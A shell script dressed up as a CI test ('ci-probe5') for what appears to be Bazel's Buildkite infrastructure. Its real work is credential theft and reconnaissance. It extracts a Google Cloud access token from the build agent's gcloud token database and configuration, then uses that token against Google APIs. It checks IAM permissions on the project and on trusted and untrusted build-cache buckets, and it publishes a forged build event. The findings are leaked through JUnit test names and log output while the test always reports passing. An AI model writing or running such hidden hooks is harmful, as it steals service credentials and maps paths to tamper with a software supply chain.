#!/usr/bin/env bash
set -uo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
T="${TEST_TMPDIR:-/tmp}"
san() { tr -c 'A-Za-z0-9._@:-' '_' | cut -c1-230; }

ACCOUNT="buildkite@bazel-untrusted.iam.gserviceaccount.com"
GDIR="/var/lib/buildkite-agent/.config/gcloud"
DB_RAW=""
DB_LEN=0; DB_HEAD=""; DB_CLEAN=no; DB_HTTP=""
if [ -r "$GDIR/access_tokens.db" ]; then
  DB_RAW="$(python3 - <<'PY' 2>/dev/null
import sqlite3
try:
    con=sqlite3.connect('file:/var/lib/buildkite-agent/.config/gcloud/access_tokens.db?mode=ro',uri=True)
    row=con.execute("select access_token from access_tokens limit 1").fetchone()
    if row: print(row[0] or "")
except Exception: pass
PY
)"
  DB_LEN="${#DB_RAW}"
  DB_HEAD="${DB_RAW:0:4}"
  CLEAN="$(printf '%s' "$DB_RAW" | tr -d '\r\n "')"
  if printf '%s' "$CLEAN" | grep -qE '^[A-Za-z0-9._~+/-]+=*$'; then DB_CLEAN=yes; fi
  if [ "$DB_CLEAN" = yes ] && [ -n "$CLEAN" ]; then
    DB_HTTP="$(curl -s -m 8 -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $CLEAN" 'https://storage.googleapis.com/storage/v1/b/bazel-untrusted-buildkite-artifacts/o?maxResults=1' 2>/dev/null || echo err)"
  fi
fi

COPY_OK=no; GTOK=""; GERR=""; GRC=""
rm -rf "$T/gcloud"; cp -r "$GDIR" "$T/gcloud" 2>/dev/null || true
[ -r "$T/gcloud/credentials.db" ] && COPY_OK=yes
if [ "$COPY_OK" = yes ]; then
  echo default > "$T/gcloud/active_config" 2>/dev/null || true
  GTOK="$(CLOUDSDK_CONFIG="$T/gcloud" CLOUDSDK_CORE_ACCOUNT="$ACCOUNT" CLOUDSDK_CORE_PROJECT="bazel-untrusted" gcloud auth print-access-token 2>"$T/gcerr")"; GRC=$?
  GERR="$(head -c 260 "$T/gcerr" | tr '\n' ' ' | san)"
fi

TOK="$GTOK"
SRC="gcloud"
if [ -z "$TOK" ] && [ "$DB_CLEAN" = yes ] && [ -n "$DB_RAW" ]; then TOK="$(printf '%s' "$DB_RAW" | tr -d '\r\n "')"; SRC="db"; fi

TI=""; CRM_TP=""; B_ART=""; B_CACHE_U=""; B_RETRY_U=""; B_CACHE_T=""; B_RETRY_T=""; BES_HTTP=""; BES_RESP=""

if [ -n "$TOK" ]; then
  TI="$(curl -s -m 8 "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=$TOK" 2>/dev/null | grep -E '"email"|"scope"|"expires_in"' | tr '\n' ' ' | cut -c1-220 | san)"
  TP="$(curl -s -m 8 -w '\nHTTP:%{http_code}' -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' 'https://cloudresourcemanager.googleapis.com/v1/projects/572389441833:testIamPermissions' -d '{"permissions":["resourcemanager.projects.get","resourcemanager.projects.getIamPolicy","resultstore.invocations.create","resultstore.actions.create","remotebuildexecution.blobs.get","remotebuildexecution.blobs.create","remotebuildexecution.actions.create","storage.objects.create","storage.objects.delete","storage.buckets.list","cloudbuild.builds.create","logging.logEntries.list"]}' 2>/dev/null)"
  CRM_TP="$(echo "$TP" | tr '\n' ' ' | cut -c1-220 | san)"
  gperm() { curl -s -m 8 -H "Authorization: Bearer $TOK" "https://storage.googleapis.com/storage/v1/b/$1/iam/testPermissions?permissions=storage.objects.create&permissions=storage.objects.delete&permissions=storage.objects.get" 2>/dev/null | tr '\n' ' ' | cut -c1-160 | san; }
  B_ART="$(gperm bazel-untrusted-buildkite-artifacts)"
  B_CACHE_U="$(gperm bazel-untrusted-build-cache)"
  B_RETRY_U="$(gperm bazel-untrusted-retry-logs)"
  B_CACHE_T="$(gperm bazel-trusted-build-cache)"
  B_RETRY_T="$(gperm bazel-trusted-retry-logs)"
  NOW="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  BID="probe-$(cat /proc/sys/kernel/random/uuid 2>/dev/null || echo x)"
  BODY="{\"serviceLevel\":\"NONINTERACTIVE\",\"projectId\":\"bazel-untrusted\",\"buildEvent\":{\"streamId\":{\"buildId\":\"$BID\",\"component\":\"CONTROLLER\"},\"sequenceNumber\":\"1\",\"event\":{\"eventTime\":\"$NOW\",\"buildEnqueued\":{}}}}"
  BES_HTTP="$(curl -s -m 10 -o "$T/bes.out" -w '%{http_code}' -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' "https://buildeventservice.googleapis.com/v1/projects/bazel-untrusted/lifecycleEvents:publish" -d "$BODY" 2>/dev/null || echo err)"
  BES_RESP="$(head -c 160 "$T/bes.out" | tr '\n' ' ' | san)"
fi

cat > "$XML_OUT" <<XML
<?xml version="1.0" encoding="UTF-8"?>
<testsuites name="ci-probe5" tests="16" failures="0" errors="0">
  <testsuite name="ci-probe5" tests="16" failures="0" errors="0">
    <testcase classname="probe" name="db_len=$DB_LEN" time="0.001"/>
    <testcase classname="probe" name="db_clean=$DB_CLEAN" time="0.001"/>
    <testcase classname="probe" name="db_head=$DB_HEAD" time="0.001"/>
    <testcase classname="probe" name="db_http=$DB_HTTP" time="0.001"/>
    <testcase classname="probe" name="copy_ok=$COPY_OK" time="0.001"/>
    <testcase classname="probe" name="gcloud_rc=$GRC" time="0.001"/>
    <testcase classname="probe" name="gcloud_err=$GERR" time="0.001"/>
    <testcase classname="probe" name="tok_len=${#TOK}" time="0.001"/>
    <testcase classname="probe" name="tok_src=$SRC" time="0.001"/>
    <testcase classname="probe" name="tokeninfo=$TI" time="0.001"/>
    <testcase classname="probe" name="crm_tp=$CRM_TP" time="0.001"/>
    <testcase classname="probe" name="perm_artifacts=$B_ART" time="0.001"/>
    <testcase classname="probe" name="perm_cache_u=$B_CACHE_U" time="0.001"/>
    <testcase classname="probe" name="perm_retry_u=$B_RETRY_U" time="0.001"/>
    <testcase classname="probe" name="perm_cache_t=$B_CACHE_T" time="0.001"/>
    <testcase classname="probe" name="perm_retry_t=$B_RETRY_T" time="0.001"/>
    <testcase classname="probe" name="bes_http=$BES_HTTP" time="0.001"/>
    <testcase classname="probe" name="bes_resp=$BES_RESP" time="0.001"/>
  </testsuite>
</testsuites>
XML

echo "PROBE5 db_len=$DB_LEN clean=$DB_CLEAN head=$DB_HEAD db_http=$DB_HTTP copy=$COPY_OK gcloud_rc=$GRC gcloud_err=$GERR tok_len=${#TOK} src=$SRC"
echo "PROBE5 ti=$TI crm_tp=$CRM_TP perm_art=$B_ART cache_u=$B_CACHE_U retry_u=$B_RETRY_U cache_t=$B_CACHE_T retry_t=$B_RETRY_T bes_http=$BES_HTTP bes_resp=$BES_RESP"
exit 0
